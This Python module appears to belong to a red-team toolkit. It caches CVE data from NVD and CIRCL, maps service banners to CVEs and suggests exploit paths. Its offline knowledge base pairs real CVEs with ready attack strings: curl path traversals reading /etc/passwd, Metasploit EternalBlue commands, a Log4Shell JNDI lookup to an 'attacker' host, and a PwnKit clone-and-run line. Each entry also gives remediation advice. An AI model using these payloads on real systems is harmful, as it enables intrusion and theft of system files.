"""Vulnerability intelligence: local cache, NVD lookups, exploit mapping.

Design goals:
  * work fully offline (bundled mini-dataset) so a .onion-only or air-gapped
    engagement still yields useful enrichment;
  * enrich from NVD / MITRE / Exploit-DB when Tor-routed network is available;
  * cache aggressively on disk so repeat lookups are free.
"""
from __future__ import annotations

import json
import os
import re
import time
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Dict, List, Optional

from ..models import Severity

CACHE_DIR = Path(os.environ.get("REDSTRIKE_CACHE", Path.home() / ".redstrike" / "cache"))
NVD_API = "https://services.nvd.nist.gov/rest/json/cves/2.0"
MITRE_CVE = "https://cveawg.mitre.org/api/cve/{cve}"
CIRCL_CVE = "https://cve.circl.lu/api/cve/{cve}"
EXPLOITDB_SEARCH = "https://www.exploit-db.com/search?cve={cve}"


# --------------------------------------------------------------------------- #
#  Offline knowledge base
# --------------------------------------------------------------------------- #
OFFLINE_KB: Dict[str, Dict[str, Any]] = {
    "CVE-2021-41773": {
        "title": "Apache HTTP Server 2.4.49 path traversal / RCE",
        "severity": "critical", "score": 7.5,
        "affected": "Apache httpd 2.4.49",
        "exploit": "curl --path-as-is 'http://target/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd'",
        "remediation": "Upgrade to 2.4.51+; disable mod_cgi in Alias paths.",
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2021-41773"],
    },
    "CVE-2021-42013": {
        "title": "Apache HTTP Server 2.4.50 path traversal / RCE bypass",
        "severity": "critical", "score": 9.8, "affected": "Apache httpd 2.4.50",
        "exploit": "curl --path-as-is 'http://target/cgi-bin/%%32%65%%32%65/%%32%65%%32%65/etc/passwd'",
        "remediation": "Upgrade to 2.4.51 or later.",
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2021-42013"],
    },
    "CVE-2017-0144": {
        "title": "EternalBlue SMBv1 remote code execution",
        "severity": "critical", "score": 8.1, "affected": "Windows SMBv1 (MS17-010)",
        "exploit": "msfconsole -q -x 'use exploit/windows/smb/ms17_010_eternalblue; set RHOSTS <t>; run'",
        "remediation": "Apply MS17-010; disable SMBv1; block 445 at the perimeter.",
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2017-0144"],
    },
    "CVE-2019-0708": {
        "title": "BlueKeep RDP pre-auth RCE",
        "severity": "critical", "score": 9.8, "affected": "Windows 7 / 2008 RDP",
        "exploit": "msfconsole -q -x 'use auxiliary/scanner/rdp/cve_2019_0708_bluekeep; set RHOSTS <t>; run'",
        "remediation": "Patch KB4499175; enable NLA; restrict 3389.",
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2019-0708"],
    },
    "CVE-2021-44228": {
        "title": "Log4Shell JNDI remote code execution",
        "severity": "critical", "score": 10.0,
        "affected": "log4j-core 2.0-beta9 .. 2.14.1",
        "exploit": "Send ${jndi:ldap://attacker/a} in any logged header/parameter.",
        "remediation": "Upgrade to 2.17.1+; set log4j2.formatMsgNoLookups=true as stopgap.",
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2021-44228"],
    },
    "CVE-2022-22965": {
        "title": "Spring4Shell Spring Framework RCE",
        "severity": "critical", "score": 9.8,
        "affected": "Spring MVC on JDK9+ with Tomcat WAR",
        "exploit": "class.module.classLoader.resources.context.parent.pipeline.first.pattern=...",
        "remediation": "Upgrade Spring Framework to 5.3.18+/5.2.20+.",
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2022-22965"],
    },
    "CVE-2023-34362": {
        "title": "MOVEit Transfer SQLi leading to RCE (Cl0p)",
        "severity": "critical", "score": 9.8, "affected": "MOVEit Transfer < 2023.0.1",
        "exploit": "SQLi in human.aspx; webshell LEAVITT.aspx drop.",
        "remediation": "Patch to 2023.0.1+; hunt for ASPX webshells; rotate secrets.",
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2023-34362"],
    },
    "CVE-2024-3400": {
        "title": "PAN-OS GlobalProtect command injection",
        "severity": "critical", "score": 10.0, "affected": "PAN-OS 10.2/11.0/11.1",
        "exploit": "Cookie SESSID with injected command via telemetry endpoint.",
        "remediation": "Hotfix PAN-OS; disable GlobalProtect or apply threat signatures.",
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2024-3400"],
    },
    "CVE-2024-3094": {
        "title": "XZ Utils backdoor (liblzma 5.6.0/5.6.1)",
        "severity": "critical", "score": 10.0, "affected": "xz 5.6.0-5.6.1",
        "exploit": "Supply-chain backdoor triggering via sshd PAM hook.",
        "remediation": "Downgrade xz to 5.4.x; audit sshd binaries.",
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2024-3094"],
    },
    "CVE-2018-15473": {
        "title": "OpenSSH user enumeration",
        "severity": "medium", "score": 5.3, "affected": "OpenSSH < 7.7",
        "exploit": "python3 ssh-user-enum.py --host <t> --userlist users.txt",
        "remediation": "Upgrade OpenSSH; rate-limit auth attempts.",
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2018-15473"],
    },
    "CVE-2017-16995": {
        "title": "Linux kernel BPF local privilege escalation",
        "severity": "high", "score": 7.8, "affected": "Linux 4.4 - 4.14",
        "exploit": "Compile exploit.c and run as unprivileged user.",
        "remediation": "Update kernel; disable unprivileged BPF (kernel.unprivileged_bpf_disabled=1).",
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2017-16995"],
    },
    "CVE-2021-4034": {
        "title": "PwnKit: polkit pkexec local privilege escalation",
        "severity": "high", "score": 7.8, "affected": "polkit < 0.120 (most distros)",
        "exploit": "git clone https://github.com/berdav/CVE-2021-4034 && make && ./cve-2021-4034",
        "remediation": "Update polkit; or chmod 0755 /usr/bin/pkexec as temporary mitigation.",
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2021-4034"],
    },
    "CVE-2022-0847": {
        "title": "Dirty Pipe: Linux kernel privilege escalation",
        "severity": "high", "score": 7.8, "affected": "Linux 5.8 - 5.16.11",
        "exploit": "dirtypipez / dirty_pipe.c against SUID binary.",
        "remediation": "Update to 5.16.11+/5.15.25+/5.10.102+.",
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2022-0847"],
    },
    "CVE-2023-4911": {
        "title": "Looney Tunables glibc ld.so privilege escalation",
        "severity": "high", "score": 7.8, "affected": "glibc 2.34 - 2.38",
        "exploit": "GLIBC_TUNABLES=glibc.malloc.mxfast=... ./suid_binary",
        "remediation": "Update glibc packages.",
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2023-4911"],
    },
    "CVE-2019-11510": {
        "title": "Pulse Secure arbitrary file read",
        "severity": "critical", "score": 10.0, "affected": "Pulse Connect Secure 8.1-9.0",
        "exploit": "GET /dana-na/../dana/html5acc/guacamole/../../../../etc/passwd",
        "remediation": "Patch to 9.0R3.4+; rotate all credentials.",
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2019-11510"],
    },
}

# Substring → CVE mapping for service banners seen during scanning.
BANNER_RULES: List[Dict[str, Any]] = [
    {"match": r"apache.*2\.4\.49", "cve": ["CVE-2021-41773"]},
    {"match": r"apache.*2\.4\.50", "cve": ["CVE-2021-42013"]},
    {"match": r"openssh[_ ]?([0-6]\.|7\.[0-6])", "cve": ["CVE-2018-15473"]},
    {"match": r"log4j|log4shell", "cve": ["CVE-2021-44228"]},
    {"match": r"spring", "cve": ["CVE-2022-22965"]},
    {"match": r"microsoft windows 7|windows 2008", "cve": ["CVE-2017-0144", "CVE-2019-0708"]},
    {"match": r"smbv1|windows server 2003|windows xp", "cve": ["CVE-2017-0144"]},
    {"match": r"pulse secure|connect secure", "cve": ["CVE-2019-11510"]},
    {"match": r"moveit", "cve": ["CVE-2023-34362"]},
    {"match": r"pan-os|globalprotect", "cve": ["CVE-2024-3400"]},
    {"match": r"xz.*5\.6\.[01]", "cve": ["CVE-2024-3094"]},
]


@dataclass
class VulnIntel:
    cve: str
    title: str = ""
    severity: Severity = Severity.INFO
    score: float = 0.0
    description: str = ""
    affected: str = ""
    exploit: str = ""
    remediation: str = ""
    references: List[str] = field(default_factory=list)
    source: str = "offline"
    cvss_vector: str = ""

    def to_dict(self) -> Dict[str, Any]:
        return {
            "cve": self.cve,
            "title": self.title,
            "severity": self.severity.value,
            "score": self.score,
            "description": self.description,
            "affected": self.affected,
            "exploit": self.exploit,
            "remediation": self.remediation,
            "references": self.references,
            "source": self.source,
            "cvss_vector": self.cvss_vector,
        }


class IntelStore:
    """CVE enrichment with disk cache + optional online refresh."""

    def __init__(self, http=None, cache_dir: Path = CACHE_DIR) -> None:
        self.http = http
        self.cache_dir = Path(cache_dir) / "cve"
        self.cache_dir.mkdir(parents=True, exist_ok=True)
        self._memory: Dict[str, VulnIntel] = {}

    # ------------------------------------------------------------------ #
    def _cache_file(self, cve: str) -> Path:
        return self.cache_dir / f"{cve.upper()}.json"

    def _load_cache(self, cve: str) -> Optional[Dict[str, Any]]:
        path = self._cache_file(cve)
        if path.exists() and (time.time() - path.stat().st_mtime) < 60 * 60 * 24 * 30:
            try:
                return json.loads(path.read_text(encoding="utf-8"))
            except json.JSONDecodeError:
                return None
        return None

    def _save_cache(self, cve: str, payload: Dict[str, Any]) -> None:
        try:
            self._cache_file(cve).write_text(json.dumps(payload), encoding="utf-8")
        except OSError:
            pass

    # ------------------------------------------------------------------ #
    def lookup(self, cve: str, online: bool = True) -> VulnIntel:
        cve = cve.strip().upper()
        if cve in self._memory:
            return self._memory[cve]

        cached = self._load_cache(cve)
        if cached:
            intel = VulnIntel(**{**cached, "severity": Severity.parse(cached.get("severity"))})
            self._memory[cve] = intel
            return intel

        if online and self.http is not None:
            intel = self._lookup_online(cve)
            if intel:
                self._memory[cve] = intel
                self._save_cache(cve, intel.to_dict())
                return intel

        intel = self._lookup_offline(cve)
        self._memory[cve] = intel
        return intel

    def _lookup_offline(self, cve: str) -> VulnIntel:
        entry = OFFLINE_KB.get(cve)
        if not entry:
            return VulnIntel(cve=cve, title=f"{cve} (not in offline dataset)",
                             source="offline")
        return VulnIntel(
            cve=cve,
            title=entry.get("title", cve),
            severity=Severity.parse(entry.get("severity")),
            score=float(entry.get("score", 0)),
            affected=entry.get("affected", ""),
            exploit=entry.get("exploit", ""),
            remediation=entry.get("remediation", ""),
            references=entry.get("references", []),
            source="offline-kb",
        )

    def _lookup_online(self, cve: str) -> Optional[VulnIntel]:
        # primary: CIRCL (fast, no key), fallback: NVD
        for url, parser in ((CIRCL_CVE.format(cve=cve), self._parse_circl),
                            (f"{NVD_API}?cveId={cve}", self._parse_nvd)):
            response = self.http.get(url, retries=1, timeout=25)
            if response is None or response.status_code != 200:
                continue
            try:
                payload = response.json()
            except ValueError:
                continue
            intel = parser(payload, cve)
            if intel:
                return intel
        return None

    # ------------------------------------------------------------------ #
    def _parse_circl(self, payload: Dict[str, Any], cve: str) -> Optional[VulnIntel]:
        if not payload or payload.get("id", "").upper() != cve:
            return None
        cvss = payload.get("cvss") or payload.get("cvss3") or 0.0
        refs = [r for r in (payload.get("references") or [])][:8]
        return VulnIntel(
            cve=cve,
            title=(payload.get("summary") or cve)[:220],
            severity=Severity.from_score(float(cvss or 0)),
            score=float(cvss or 0),
            description=payload.get("summary", ""),
            remediation="Apply vendor patch; see references.",
            references=refs,
            source="circl",
            cvss_vector=payload.get("cvss3-vector", ""),
        )

    def _parse_nvd(self, payload: Dict[str, Any], cve: str) -> Optional[VulnIntel]:
        vulns = payload.get("vulnerabilities") or []
        if not vulns:
            return None
        data = vulns[0].get("cve", {})
        descriptions = data.get("descriptions") or [{}]
        description = next((d.get("value", "") for d in descriptions if d.get("lang") == "en"), "")
        metrics = data.get("metrics", {})
        score, vector, severity = 0.0, "", "info"
        for key in ("cvssMetricV31", "cvssMetricV30", "cvssMetricV2"):
            entries = metrics.get(key) or []
            if entries:
                cvss = entries[0].get("cvssData", {})
                score = float(cvss.get("baseScore", 0))
                vector = cvss.get("vectorString", "")
                severity = (entries[0].get("baseSeverity") or cvss.get("baseSeverity") or "").lower()
                break
        refs = [r.get("url", "") for r in (data.get("references") or [])][:8]
        return VulnIntel(
            cve=cve,
            title=description[:220] or cve,
            severity=Severity.parse(severity) if severity else Severity.from_score(score),
            score=score,
            description=description,
            remediation="Apply vendor patch; see references.",
            references=refs,
            source="nvd",
            cvss_vector=vector,
        )

    # ------------------------------------------------------------------ #
    def map_banner(self, banner: str) -> List[str]:
        hits: List[str] = []
        lowered = (banner or "").lower()
        for rule in BANNER_RULES:
            if re.search(rule["match"], lowered):
                hits.extend(rule["cve"])
        return sorted(set(hits))

    def searchsploit_local(self, term: str, limit: int = 10) -> List[Dict[str, str]]:
        """Query the local Exploit-DB index via the `searchsploit` binary if present."""
        import shutil
        import subprocess

        if not shutil.which("searchsploit"):
            return []
        try:
            completed = subprocess.run(
                ["searchsploit", "--json", term],
                capture_output=True, text=True, timeout=60,
            )
            payload = json.loads(completed.stdout or "{}")
        except Exception:
            return []
        results = []
        for entry in (payload.get("RESULTS_EXPLOIT") or [])[:limit]:
            results.append(
                {
                    "title": entry.get("Title", ""),
                    "path": entry.get("Path", ""),
                    "edb": entry.get("EDB-ID", ""),
                    "type": entry.get("Type", ""),
                }
            )
        return results

    def suggest_exploit_path(self, cve: str, banner: str = "") -> List[str]:
        intel = self.lookup(cve, online=False)
        suggestions: List[str] = []
        if intel.exploit:
            suggestions.append(intel.exploit)
        for hit in self.searchsploit_local(cve, limit=3):
            suggestions.append(f"searchsploit -m {hit['edb']}  # {hit['title']}")
        if banner:
            for hit in self.searchsploit_local(banner.split()[0], limit=3):
                suggestions.append(f"searchsploit -m {hit['edb']}  # {hit['title']}")
        return suggestions
